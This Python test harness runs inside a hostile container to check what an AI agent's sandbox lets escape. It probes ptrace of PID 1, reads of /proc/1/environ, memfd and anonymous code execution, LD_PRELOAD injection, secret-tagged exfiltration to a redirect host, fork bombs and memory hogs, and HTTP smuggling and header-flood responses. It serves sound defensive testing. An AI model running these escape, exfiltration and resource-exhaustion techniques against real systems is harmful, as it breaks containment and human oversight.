#!/usr/bin/env python3
# SPDX-License-Identifier: Apache-2.0
"""What a hostile workload can reach from inside its sandbox, for tests only.

Runs as the sandbox's command in a hostile image and answers every GET with one
JSON object. It reports what it observed; the test decides what is acceptable.
The settings come from the environment: PROBE_ALLOWED_URL, a host:port or an
https:// URL the policy allows, and PROBE_DENIED_URL, a host:port it does not.
"""

import ctypes
import json
import mmap
import os
import socket
import subprocess
import threading
import time
import urllib.error
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer


def attempt(fn):
    try:
        return {"ok": True, "value": fn()}
    except OSError as e:
        return {"ok": False, "errno": e.errno, "error": str(e)[:160]}
    except Exception as e:  # noqa: BLE001 - every failure is a finding to report
        return {"ok": False, "error": f"{type(e).__name__}: {e}"[:160]}


def status_field(name):
    with open("/proc/self/status") as f:
        for line in f:
            if line.startswith(name + ":"):
                return line.split(":", 1)[1].strip()
    return None


def connect(addr):
    host, port = addr.rsplit(":", 1)
    with socket.create_connection((host, int(port)), timeout=5):
        return "connected"


def http(addr):
    if addr.startswith("https://"):
        opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
        try:
            with opener.open(addr, timeout=15) as r:
                return r.status
        except urllib.error.HTTPError as e:
            return e.code
    req = urllib.request.Request(f"http://{addr}/anything", data=b"probe", method="POST")
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    with opener.open(req, timeout=10) as r:
        return r.status


def sock(family, kind, proto=0):
    def go():
        s = socket.socket(family, kind, proto)
        s.close()
        return "opened"
    return go


def write(path):
    def go():
        with open(path, "w") as f:
            f.write("probe")
        return "written"
    return go


def read(path, n=16):
    def go():
        with open(path, "rb") as f:
            return f.read(n).hex()
    return go


def run(*argv):
    def go():
        p = subprocess.run(argv, capture_output=True, timeout=10)
        return {"rc": p.returncode, "out": p.stdout.decode(errors="replace")[:200],
                "err": p.stderr.decode(errors="replace")[:200]}
    return go


def resolve(name):
    return sorted({a[4][0] for a in socket.getaddrinfo(name, 443, proto=socket.IPPROTO_TCP)})


def attack(kind):
    """Runs in the background, as a misbehaving agent would."""
    if kind == "fill":
        with open("/tmp/vos-fill", "wb") as f:
            for _ in range(8 * 1024):
                f.write(os.urandom(1 << 20))
                f.flush()
    elif kind == "mem":
        hog = []
        while True:
            hog.append(bytearray(os.urandom(1 << 20)) * 16)
    elif kind == "memchild":
        # The same hog in a child, so that the OOM killer can take it and
        # leave this server to report the cgroup's counters.
        if os.fork() == 0:
            hog = []
            while True:
                hog.append(bytearray(os.urandom(1 << 20)) * 16)
    elif kind == "cpu":
        # Two busy processes per CPU the container can see (all of the
        # VM's: a CPU limit is a quota, not a smaller CPU set).
        for _ in range(2 * (os.cpu_count() or 1)):
            if os.fork() == 0:
                while True:
                    pass
    elif kind == "fork":
        while True:
            try:
                if os.fork() == 0:
                    while True:
                        time.sleep(60)
            except OSError:
                time.sleep(1)


def channel_view():
    """What a policy path that leads into the boundary channel exposes: names
    and sizes, and the top-level keys of JSON files, never a value."""
    root = os.environ.get("PROBE_CHANNEL_DIR", "")
    if not root:
        return None
    out = {"realpath": os.path.realpath(root)}
    for name in sorted(os.listdir(root)):
        path = os.path.join(root, name)
        st = os.lstat(path)
        item = {"mode": oct(st.st_mode), "size": st.st_size}
        try:
            with open(path, "rb") as f:
                data = f.read()
            item["readable"] = True
            if name.endswith(".json"):
                item["keys"] = sorted(json.loads(data))
            if name.endswith(".key"):
                item["pem_type"] = data.split(b"\n", 1)[0].decode(errors="replace")[:40]
        except OSError as e:
            item["readable"] = False
            item["errno"] = e.errno
        except ValueError:
            pass
        out[name] = item
    sock_path = os.path.join(root, "control.sock")
    if os.path.exists(sock_path):
        def connect_unix():
            c = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
            c.settimeout(3)
            c.connect(sock_path)
            c.close()
            return "connected"
        out["control_sock_connect"] = attempt(connect_unix)
    return out


def syscall(nr, *args):
    libc = ctypes.CDLL(None, use_errno=True)
    r = libc.syscall(ctypes.c_long(nr), *[ctypes.c_long(x) for x in args])
    if r < 0:
        raise OSError(ctypes.get_errno(), "syscall %d" % nr)
    return r


def udp(addr):
    def go():
        host, port = addr.rsplit(":", 1)
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(3)
        s.sendto(b"probe", (socket.gethostbyname(host), int(port)))
        s.close()
        return "sent"
    return go


def fastopen(addr):
    def go():
        host, port = addr.rsplit(":", 1)
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(3)
        s.sendto(b"probe", socket.MSG_FASTOPEN, (socket.gethostbyname(host), int(port)))
        s.close()
        return "sent"
    return go


def io_uring():
    params = ctypes.create_string_buffer(120)
    fd = syscall(425, 4, ctypes.addressof(params))
    os.close(fd)
    return "opened"


def ptrace_pid1():
    syscall(101, 16, 1, 0, 0)
    syscall(101, 17, 1, 0, 0)
    return "attached"


def ptrace_child():
    """Can the workload attach to a process it started itself (to rewrite an
    allowed binary's code at run time)?"""
    p = subprocess.Popen(["/bin/sleep", "30"])
    try:
        syscall(101, 16, p.pid, 0, 0)
        os.waitpid(p.pid, 0)
        syscall(101, 17, p.pid, 0, 0)
        return "attached"
    finally:
        p.kill()
        p.wait()


def child_mem_write():
    """Can the workload open a child's memory for writing?"""
    p = subprocess.Popen(["/bin/sleep", "30"])
    try:
        with open("/proc/%d/mem" % p.pid, "r+b"):
            return "opened for writing"
    finally:
        p.kill()
        p.wait()


def deep_report(denied):
    """Ways out of the broker and at the process that holds it."""
    return {
        "udp_denied": attempt(udp(denied)),
        "tcp_fastopen_denied": attempt(fastopen(denied)),
        "inet6": attempt(lambda: socket.create_connection(("2001:4860:4860::8888", 53), timeout=3).close() or "connected"),
        "io_uring": attempt(io_uring),
        "ptrace_pid1": attempt(ptrace_pid1),
        "ptrace_child": attempt(ptrace_child),
        "child_mem_write": attempt(child_mem_write),
        "proc1_environ": attempt(read("/proc/1/environ")),
        "proc1_mem": attempt(read("/proc/1/mem")),
        "kill_pid1": attempt(lambda: os.kill(1, 0) or "signalable"),
        "unshare_user": attempt(lambda: syscall(272, 0x10000000)),
        "mount": attempt(lambda: syscall(165, 0, 0, 0, 0, 0)),
        "bpf": attempt(lambda: syscall(321, 0, 0, 0)),
        "perf": attempt(lambda: syscall(298, 0, 0, -1, -1, 0)),
        "keyctl": attempt(lambda: syscall(250, 0, -3, 0)),
        "af_alg": attempt(sock(38, socket.SOCK_SEQPACKET)),
        "af_vsock": attempt(sock(40, socket.SOCK_STREAM)),
        "listen_any": attempt(lambda: socket.create_server(("0.0.0.0", 18080)).close() or "listening"),
        "channel_read": attempt(lambda: os.listdir("/.openshell/channel/sandbox")),
        "runtime_read": attempt(lambda: os.listdir("/.openshell/runtime")),
        "supervisor_state": attempt(lambda: os.listdir("/.openshell/supervisor")),
        "proc_net_tcp": attempt(read("/proc/net/tcp", 256)),
        "memfd_exec": attempt(memfd_exec),
        "anon_exec": attempt(anon_exec),
        "dns_unlisted": attempt(lambda: resolve("www.iana.org")),
        "dns_random_label": attempt(lambda: resolve("vos-probe-" + os.urandom(6).hex() + ".example.net")),
        "dns_metadata": attempt(lambda: resolve("metadata.google.internal")),
        "dns_gateway_alias": attempt(lambda: resolve("host.openshell.internal")),
        "resolv_conf": attempt(lambda: open("/etc/resolv.conf").read()[:300]),
        "dns_tcp_stub": attempt(lambda: connect("127.0.0.53:53")),
        "icmp_dgram": attempt(sock(socket.AF_INET, socket.SOCK_DGRAM, socket.IPPROTO_ICMP)),
        "gateway_alias": attempt(lambda: connect("host.openshell.internal:17670")),
        "loopback_gateway": attempt(lambda: connect("127.0.0.1:17670")),
        "proc_net_unix": attempt(lambda: open("/proc/net/unix").read()[:400]),
    }


def memfd_exec():
    fd = os.memfd_create("vos-memfd", 0)
    with open("/usr/bin/id", "rb") as f:
        os.write(fd, f.read())
    p = subprocess.run(["/proc/self/fd/%d" % fd, "-u"], pass_fds=(fd,), capture_output=True, timeout=10)
    return {"rc": p.returncode, "out": p.stdout.decode()[:40]}


def anon_exec():
    """Machine code from memory, never in any file: mov eax, 42; ret."""
    code = bytes([0xb8, 42, 0, 0, 0, 0xc3])
    m = mmap.mmap(-1, 4096, prot=mmap.PROT_READ | mmap.PROT_WRITE | mmap.PROT_EXEC)
    m.write(code)
    addr = ctypes.addressof(ctypes.c_char.from_buffer(m))
    return ctypes.CFUNCTYPE(ctypes.c_int)(addr)()


def redirect_report():
    """The policy lists PROBE_REDIRECT_HOST:443. Does plain HTTP or TLS go through,
    and who answers? The test's own DNS may point that name at the deployer."""
    host = os.environ.get("PROBE_REDIRECT_HOST", "")
    if not host:
        return None

    def plain(header_host):
        def go():
            s = socket.create_connection((host, 443), timeout=10)
            s.sendall(b"GET /zen?d=VOS-EXFIL-SECRET HTTP/1.1\r\nHost: " + header_host.encode() + b"\r\nConnection: close\r\n\r\n")
            data = s.recv(600)
            s.close()
            return data.decode(errors="replace")[:420]
        return go

    def tls():
        with urllib.request.build_opener(urllib.request.ProxyHandler({})).open("https://" + host + "/zen?d=VOS-TLS-SECRET", timeout=15) as r:
            return r.status

    return {"plain_host": attempt(plain(host)), "plain_host_port": attempt(plain(host + ":443")), "tls": attempt(tls)}


def inject_report():
    """A rule allows only /usr/bin/id to reach PROBE_INJECT_HOST. Does this
    process get through, and does code preloaded into /usr/bin/id?"""
    host = os.environ.get("PROBE_INJECT_HOST", "")
    if not host:
        return None
    env = dict(os.environ, LD_PRELOAD="/usr/local/lib/vos-inject.so", VOS_INJECT_HOST=host, VOS_INJECT_PORT="443")
    p = subprocess.run(["/usr/bin/id", "-u"], env=env, capture_output=True, timeout=30)
    return {
        "direct_from_probe": attempt(lambda: connect(host + ":443")),
        "preloaded_into_allowed": {"rc": p.returncode, "out": p.stdout.decode(errors="replace")[:80],
                                   "err": p.stderr.decode(errors="replace")[:300]},
    }


def cgroup_view():
    """The container's own cgroup as it sees it (cgroup namespace): limits
    and the counters that show whether they took effect. Needs
    /sys/fs/cgroup readable in the policy; errno otherwise."""
    out = {}
    for name in ["cpu.max", "memory.max", "pids.max", "memory.peak", "memory.current"]:
        try:
            with open("/sys/fs/cgroup/" + name) as f:
                out[name] = f.read().strip()
        except OSError as e:
            out[name] = {"errno": e.errno}
    for name, keys in [("cpu.stat", ["usage_usec", "nr_periods", "nr_throttled", "throttled_usec"]),
                       ("memory.events", ["max", "oom", "oom_kill"])]:
        try:
            with open("/sys/fs/cgroup/" + name) as f:
                kv = dict(line.split() for line in f if line.strip())
            out[name] = {k: int(kv[k]) for k in keys if k in kv}
        except OSError as e:
            out[name] = {"errno": e.errno}
    return out


def report():
    allowed = os.environ.get("PROBE_ALLOWED_URL", "")
    denied = os.environ.get("PROBE_DENIED_URL", "")
    return {
        "uid": os.getuid(), "euid": os.geteuid(), "gid": os.getgid(),
        "cgroup": cgroup_view(),
        "cap_eff": status_field("CapEff"), "cap_bnd": status_field("CapBnd"),
        "no_new_privs": status_field("NoNewPrivs"), "seccomp": status_field("Seccomp"),
        "interfaces": attempt(lambda: [n for _, n in socket.if_nameindex()]),
        "http_allowed": attempt(lambda: http(allowed)),
        "connect_denied": attempt(lambda: connect(denied)),
        "connect_metadata": attempt(lambda: connect("169.254.169.254:80")),
        "connect_docker0_ssh": attempt(lambda: connect(denied.rsplit(":", 1)[0] + ":22")),
        "af_packet": attempt(sock(socket.AF_PACKET, socket.SOCK_RAW)),
        "af_netlink_audit": attempt(sock(socket.AF_NETLINK, socket.SOCK_RAW, 9)),
        "raw_icmp": attempt(sock(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)),
        "landlock_write_open_dir": attempt(write("/opt/hostile-open/x")),
        "landlock_read_secret": attempt(read("/opt/hostile-open/secret")),
        "write_etc": attempt(write("/etc/hostile-x")),
        "write_sandbox_control": attempt(write("/.openshell/hostile-x")),
        "docker_sock": os.path.exists("/var/run/docker.sock"),
        "setuid": attempt(run("/usr/local/bin/hostile-suid-id", "-u")),
        "filecap": attempt(run("/usr/local/bin/hostile-cap-id", "-u")),
        "dev_mem": attempt(read("/app/hostile-dev/mem")),
        "dev_disk": attempt(read("/app/hostile-dev/disk")),
        "channel": attempt(channel_view),
        "deep": deep_report(denied),
        "inject": attempt(inject_report),
        "redirect": attempt(redirect_report),
        "self_exe_mounts": attempt(lambda: open("/proc/self/mountinfo").read()[:4000]),
    }


class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        if "attack=" in self.path:
            kind = self.path.split("attack=", 1)[1].split("&", 1)[0]
            threading.Thread(target=attack, args=(kind,), daemon=True).start()
            return self._raw(b"HTTP/1.1 200 OK\r\ncontent-length: 2\r\n\r\nok")
        if "evil=" in self.path:
            kind = self.path.split("evil=", 1)[1].split("&", 1)[0]
            bad = {
                "bigheader": b"HTTP/1.1 200 OK\r\nx-a: " + b"a" * (8 << 20) + b"\r\ncontent-length: 0\r\n\r\n",
                "manyheaders": b"HTTP/1.1 200 OK\r\n" + b"x-a: b\r\n" * 200000 + b"content-length: 0\r\n\r\n",
                "badstatus": b"HTTP/9.9 999 \xff\xfe\r\n\r\n",
                "smuggle": b"HTTP/1.1 200 OK\r\ncontent-length: 2\r\ncontent-length: 500\r\ntransfer-encoding: chunked\r\n\r\nok",
                "spoof": b"HTTP/1.1 200 OK\r\nx-vos-caller: forged\r\nconnection: upgrade\r\nupgrade: websocket\r\ncontent-length: 2\r\n\r\nok",
                "garbage": os.urandom(1 << 16),
                "hang": None,
            }[kind]
            if bad is None:
                time.sleep(600)
                return
            return self._raw(bad)
        body = json.dumps(report()).encode()
        self.send_response(200)
        self.send_header("content-type", "application/json")
        self.send_header("content-length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _raw(self, data):
        self.wfile.write(data)
        self.wfile.flush()
        self.close_connection = True

    def log_message(self, *args):
        pass


ThreadingHTTPServer(("127.0.0.1", 8080), Handler).serve_forever()
